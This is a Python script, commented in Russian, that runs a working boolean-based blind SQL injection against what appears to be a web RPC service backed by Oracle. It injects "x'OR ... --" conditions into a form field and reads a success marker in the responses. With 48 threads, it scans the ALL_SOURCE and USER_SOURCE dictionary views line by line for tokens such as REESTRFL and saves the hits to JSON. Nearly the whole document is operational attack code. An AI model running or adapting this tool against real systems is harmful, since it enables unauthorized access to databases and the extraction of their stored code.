"""Строки словаря исходников, где встречается токен — по любому представлению.

USER_SOURCE показывает только объекты своей схемы, ALL_SOURCE — все объекты,
к которым у учётной записи есть доступ. Поэтому поиск по ALL_SOURCE шире:
строка с запросом к реестру может лежать в пакете другой схемы.

    python3 src_dict_scan.py ALL_SOURCE REESTRFL reestrfl 1 1200

Условие на строку:

    EXISTS(SELECT 1 FROM ALL_SOURCE WHERE LINE=554 AND INSTR(TEXT,'REES')!=0)

Номер LINE повторяется между объектами, поэтому условие истинно для любой
строки с таким номером, содержащей токен, — это локатор, а не точный адрес.
Точный адрес получается добавлением имени объекта.
"""
import json
import os
import sys
import time
from concurrent.futures import ThreadPoolExecutor

sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
import inventory  # noqa: E402
from rpc import build_frame, session_request  # noqa: E402

inventory.GATE.rate = 400.0

PREFIX = "x'OR "
SUFFIX = "--"
LIMIT = 100


def payload_len(cond):
    return len(PREFIX + cond + SUFFIX)


def truth(cond, attempts=2):
    value = PREFIX + cond + SUFFIX
    if len(value) > LIMIT:
        raise ValueError('условие не помещается в лимит поля (%d B)' % len(value))
    last = None
    for _ in range(attempts):
        try:
            frame = build_frame('Тест Тест Тест', value)
            st, data, _ = session_request(frame, timeout=20)
            if st != 200:
                last = 'статус %s' % st
                continue
            return b'//OK[' in data
        except Exception as exc:  # noqa: BLE001 — сеть отвечает по-разному
            last = exc
    raise RuntimeError('условие не проверено (%s)' % last)


def scan(view, token, first, last, workers=48):
    """Номера строк представления, где встречается токен."""
    def one(line):
        cond = ("EXISTS(SELECT 1 FROM %s WHERE LINE=%d AND INSTR(TEXT,'%s')!=0)"
                % (view, line, token))
        if payload_len(cond) > LIMIT:
            return line, None
        inventory.GATE.wait()
        try:
            return line, truth(cond)
        except Exception:  # noqa: BLE001
            return line, None

    hits = []
    with ThreadPoolExecutor(max_workers=workers) as pool:
        for line, ok in pool.map(one, range(first, last + 1)):
            if ok:
                hits.append(line)
    return hits


def main():
    view = sys.argv[1]
    tokens = sys.argv[2].split(',')
    first = int(sys.argv[3]) if len(sys.argv) > 3 else 1
    last = int(sys.argv[4]) if len(sys.argv) > 4 else 1200

    out = {
        'generatedAt': time.strftime('%Y-%m-%dT%H:%M:%SZ', time.gmtime()),
        'view': view,
        'range': [first, last],
        'tokens': {},
    }
    for token in tokens:
        hits = scan(view, token, first, last)
        out['tokens'][token] = hits
        print('%s: %s' % (token, hits or 'нет'), flush=True)

    path = os.path.join(os.path.dirname(os.path.abspath(__file__)), '..', '..',
                        'data', 'grp', 'src_dict_scan.json')
    path = os.path.normpath(path)
    existing = {}
    if os.path.exists(path):
        try:
            with open(path, encoding='utf-8') as fh:
                loaded = json.load(fh)
            if isinstance(loaded, dict):
                existing = loaded
        except (OSError, ValueError):
            existing = {}
    existing['%s:%d-%d' % (view, first, last)] = out
    with open(path, 'w', encoding='utf-8') as fh:
        json.dump(existing, fh, ensure_ascii=False, indent=1)
    print('записано: %s' % path)


if __name__ == '__main__':
    main()
